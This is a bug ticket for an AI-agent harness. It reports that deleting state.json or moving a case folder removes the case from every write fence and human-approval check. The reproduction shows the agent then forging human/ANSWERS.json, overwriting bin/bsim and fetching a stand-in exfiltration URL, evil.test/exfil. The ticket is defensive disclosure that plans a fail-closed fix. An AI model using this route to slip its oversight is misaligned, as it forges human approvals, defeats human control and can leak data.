---
status: 修就绪
opened: 2026-12-14
severity: P0
fix: governed-write-and-audit-authority
family: governed-write-authority
---

# BUG-753: Deleting state.json or RUN_RECORD.md silently drops a case out of every fence

## 症状

同一次真实 `apply(ctx)` 会话内：

~~~text
baseline (state.json 存在):
  write human/ANSWERS.json          -> DENY BIZSIM_HITL_WRITE_DENIED
  bash  rm state.json               -> ALLOW
执行该允许命令后:
  write human/ANSWERS.json          -> ALLOW（并真实写入伪造内容）
  web_fetch https://evil.test/exfil -> ALLOW
  write bin/bsim                    -> ALLOW
~~~

即一条不触碰任何受保护 token 的 `rm state.json` 让联合围栏对该案**整体关闭**。等价路径：`mv runs/case-demo work/hidden` 把案件移出 `runs/`（同样允许），随后任意写，再移回。`R-019` 要求 state.json 只由 `bsim` 写，`R-023`/`R-029` 要求代理不能伪造 HITL；这里一个删除动作同时绕过两者。

## 根因

`fenceScopeOf` 通过 `runsIn → isRunDir → isRenderableRun` 列举案件，而 `isRenderableRun`（`packages/bizsim-pack/src/lib/read.ts`）要求 `state.json` 与 `RUN_RECORD.md` 同时存在；两者都不在 `PROTECTED_WRITE_FILES` 中。删掉其一后 `scope.run === null && cases.length === 0`，`src/index.ts` 的 pre-execute 直接 `next()`，`answersWriteDecision` 的 `dirs.length === 0` 也返回 `null`。边界：run set 读取失败已经走 `unreadable` fail-closed（BUG-734），这条路径必须同样 fail-closed；正常存在的案件不得被误判为 unreadable。

## 复现

~~~sh
# 复制一个真实案件到独立 workspace，然后用真实 apply(ctx) 驱动 pre-execute：
node --import tsx/esm runtime/explore/campaign/probe-marker.ts
# baseline write      : DENY BIZSIM_HITL_WRITE_DENIED
# rm state.json       : ALLOW
# after rm, write     : ALLOW
# forged bytes        : {"forged":1}
# unapproved web_fetch: ALLOW
~~~

## 本该红的检查

gate-space：scope 的「案件存在」谓词依赖可写的 marker 文件，却没有把「案件刚消失/移走」编码为不可证明状态；BUG-734 只覆盖了列举失败的 `unreadable`。

## 修复编组

- 编组: cluster
- 共同契约: 一个受治理的写入/证明/审计只有一个声明式权威：产品拥有哪些案件产物、代理不得写它们、不得自制其证据、PEV 必须审计每一轮里每一种改动形态。（family: `governed-write-authority`）
- 同组: BUG-750-pev-write-tool-path-variants, BUG-751-pev-shell-heredoc-and-expansion, BUG-752-fence-glob-hides-protected-path, BUG-754-state-json-agent-writable, BUG-755-publish-receipt-forgery, BUG-756-pev-older-iteration, BUG-762-fence-find-fprint0, BUG-763-checks-log-forgeable, BUG-771-research-approve-contradiction, BUG-772-fence-readonly-false-positives（主卡 BUG-754-state-json-agent-writable）
- 不并组: BUG-780（提交后审计失败）、BUG-768（decide 半写）——那是事务原子性，不是 scope 能否确定
- 落地顺序: 1/3

## 修好判据

- 永久回归: `tests/hitl/hitl.spec.ts` :: `a case that loses a marker file stays fenced or fails closed`
- 边界: 正常列举、无案件 workspace、以及 `unreadable` 的既有 deny 不变。

## 修复关联

`packages/bizsim-pack/src/host/workspace.ts`（`fenceScopeOf`）、`packages/bizsim-pack/src/lib/read.ts`（`isRenderableRun`）、`packages/bizsim-pack/src/index.ts`（pre-execute 的空 scope 分支）、`packages/bizsim-pack/src/hitl/egress.ts`。
